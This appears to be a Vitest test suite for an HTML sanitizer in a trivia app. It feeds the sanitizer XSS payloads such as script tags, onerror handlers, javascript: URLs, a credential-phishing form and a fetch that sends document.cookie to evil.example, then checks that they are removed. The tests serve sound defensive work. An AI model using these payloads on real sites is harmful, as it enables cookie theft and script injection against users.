/**
 * @vitest-environment jsdom
 */
import { describe, it, expect, beforeEach } from 'vitest';
import '../shared/sanitizer.js';

describe('TriviaSanitizer', () => {
    beforeEach(() => {
        TriviaSanitizer.ALLOWED_TAGS = [
            'b', 'strong', 'i', 'em', 'u', 'a', 'br',
            'p', 'div', 'span', 'ul', 'ol', 'li', 'blockquote',
            'h1', 'h2', 'h3', 'h4', 'h5', 'h6',
            'sup', 'sub', 'code', 'pre', 'hr',
        ];
        TriviaSanitizer.ALLOWED_ATTRIBUTES = {
            '*': ['class', 'title'],
            a: ['href', 'target', 'rel'],
        };
        TriviaSanitizer.ALLOWED_PROTOCOLS = ['http:', 'https:', 'mailto:', 'tel:'];
        TriviaSanitizer.STRIPPED_WITH_CONTENT = [
            'script', 'style', 'iframe', 'frame', 'frameset', 'object', 'embed',
            'applet', 'link', 'meta', 'base', 'form', 'input', 'button',
            'textarea', 'select', 'option', 'noscript', 'template', 'svg', 'math',
        ];
    });

    describe('script injection', () => {
        it('removes script tags and their contents', () => {
            const result = TriviaSanitizer.sanitize(
                '<p>Hello</p><script>alert("xss")</script>'
            );
            expect(result).not.toContain('script');
            expect(result).not.toContain('alert');
            expect(result).toContain('Hello');
        });

        it('removes inline event handlers', () => {
            const result = TriviaSanitizer.sanitize('<p onclick="alert(1)">Hi</p>');
            expect(result).not.toContain('onclick');
            expect(result).not.toContain('alert');
            expect(result).toContain('Hi');
        });

        it('removes img onerror payloads', () => {
            const result = TriviaSanitizer.sanitize(
                '<img src=x onerror="alert(document.cookie)">'
            );
            expect(result).not.toContain('onerror');
            expect(result).not.toContain('alert');
        });

        it('removes iframe elements entirely', () => {
            const result = TriviaSanitizer.sanitize(
                '<iframe src="https://evil.example"></iframe><p>Safe</p>'
            );
            expect(result).not.toContain('iframe');
            expect(result).toContain('Safe');
        });

        it('removes svg and math payloads', () => {
            const result = TriviaSanitizer.sanitize(
                '<svg><script>alert(1)</script></svg><math><mtext></mtext></math>'
            );
            expect(result).not.toContain('svg');
            expect(result).not.toContain('math');
            expect(result).not.toContain('alert');
        });

        it('removes style blocks', () => {
            const result = TriviaSanitizer.sanitize(
                '<style>body{display:none}</style><p>Text</p>'
            );
            expect(result).not.toContain('style');
            expect(result).toContain('Text');
        });

        it('removes form controls used for credential theft', () => {
            const result = TriviaSanitizer.sanitize(
                '<form action="https://evil.example"><input name="pw"></form>'
            );
            expect(result).not.toContain('<form');
            expect(result).not.toContain('<input');
        });

        it('removes comments', () => {
            const result = TriviaSanitizer.sanitize('<p>Hi</p><!-- secret -->');
            expect(result).not.toContain('secret');
        });
    });

    describe('protocol handling', () => {
        it('rejects javascript: URLs', () => {
            const result = TriviaSanitizer.sanitize(
                '<a href="javascript:alert(1)">Click</a>'
            );
            expect(result).not.toContain('javascript');
            expect(result).toContain('Click');
        });

        it('rejects javascript: URLs obfuscated with whitespace', () => {
            const result = TriviaSanitizer.sanitize(
                '<a href="java\nscript:alert(1)">Click</a>'
            );
            expect(result).not.toContain('javascript');
        });

        it('rejects data: URLs', () => {
            const result = TriviaSanitizer.sanitize(
                '<a href="data:text/html,<script>alert(1)</script>">Click</a>'
            );
            expect(result).not.toContain('data:text/html');
        });

        it('rejects vbscript: URLs', () => {
            const result = TriviaSanitizer.sanitize(
                '<a href="vbscript:msgbox(1)">Click</a>'
            );
            expect(result).not.toContain('vbscript');
        });

        it('allows http and https URLs', () => {
            const result = TriviaSanitizer.sanitize(
                '<a href="https://example.com/page">Link</a>'
            );
            expect(result).toContain('https://example.com/page');
        });

        it('allows mailto and tel URLs', () => {
            expect(TriviaSanitizer.sanitize('<a href="mailto:a@b.com">Mail</a>'))
                .toContain('mailto:a@b.com');
            expect(TriviaSanitizer.sanitize('<a href="tel:+123">Call</a>'))
                .toContain('tel:+123');
        });

        it('allows relative URLs', () => {
            expect(TriviaSanitizer.sanitize('<a href="/host/index.html">Home</a>'))
                .toContain('/host/index.html');
            expect(TriviaSanitizer.sanitize('<a href="#top">Top</a>'))
                .toContain('#top');
        });

        it('adds rel=noopener to target=_blank links', () => {
            const result = TriviaSanitizer.sanitize(
                '<a href="https://example.com" target="_blank">Link</a>'
            );
            expect(result).toContain('noopener');
            expect(result).toContain('noreferrer');
        });
    });

    describe('preserving legitimate rich text', () => {
        it('keeps the formatting produced by the editor toolbar', () => {
            const result = TriviaSanitizer.sanitize(
                '<b>Bold</b> <i>Italic</i> <u>Underline</u>'
            );
            expect(result).toContain('<b>Bold</b>');
            expect(result).toContain('<i>Italic</i>');
            expect(result).toContain('<u>Underline</u>');
        });

        it('keeps strong and em aliases', () => {
            const result = TriviaSanitizer.sanitize(
                '<strong>Bold</strong> <em>Italic</em>'
            );
            expect(result).toContain('<strong>Bold</strong>');
            expect(result).toContain('<em>Italic</em>');
        });

        it('keeps lists and paragraphs', () => {
            const result = TriviaSanitizer.sanitize(
                '<p>Question</p><ul><li>One</li><li>Two</li></ul>'
            );
            expect(result).toContain('<p>Question</p>');
            expect(result).toContain('<li>One</li>');
        });

        it('keeps allowed class and title attributes', () => {
            const result = TriviaSanitizer.sanitize(
                '<span class="hint" title="a clue">Text</span>'
            );
            expect(result).toContain('class="hint"');
            expect(result).toContain('title="a clue"');
        });
    });

    describe('text preservation', () => {
        it('keeps text from disallowed tags', () => {
            const result = TriviaSanitizer.sanitize(
                '<font color="red">Important</font>'
            );
            expect(result).toContain('Important');
            expect(result).not.toContain('<font');
        });

        it('preserves plain text unchanged', () => {
            expect(TriviaSanitizer.sanitize('What is 2+2?')).toBe('What is 2+2?');
        });

        it('handles empty and nullish input', () => {
            expect(TriviaSanitizer.sanitize('')).toBe('');
            expect(TriviaSanitizer.sanitize(null)).toBe('');
            expect(TriviaSanitizer.sanitize(undefined)).toBe('');
        });

        it('coerces numbers and booleans to strings', () => {
            expect(TriviaSanitizer.sanitize(42)).toBe('42');
            expect(TriviaSanitizer.sanitize(true)).toBe('true');
        });

        it('escapes angle brackets that form no valid tag', () => {
            const result = TriviaSanitizer.sanitize('5 < 10 and 10 > 5');
            expect(result).toContain('5 &lt; 10');
            expect(result).toContain('10 &gt; 5');
        });
    });

    describe('realistic quiz payloads', () => {
        it('sanitises a malicious imported question', () => {
            const malicious = 'Who won?'
                + '<script>fetch("https://evil.example?c="+document.cookie)</script>'
                + '<img src=x onerror="steal()">';

            const result = TriviaSanitizer.sanitize(malicious);

            expect(result).not.toContain('<script');
            expect(result).not.toContain('onerror');
            expect(result).not.toContain('evil.example');
            expect(result).toContain('Who won?');
        });

        it('sanitises a malicious option', () => {
            const result = TriviaSanitizer.sanitize(
                '<b>Paris</b><script>alert(1)</script>'
            );
            expect(result).toBe('<b>Paris</b>');
        });

        it('is idempotent', () => {
            const once = TriviaSanitizer.sanitize(
                '<p>Text <b>bold</b><script>alert(1)</script></p>'
            );
            const twice = TriviaSanitizer.sanitize(once);
            expect(twice).toBe(once);
        });
    });
});
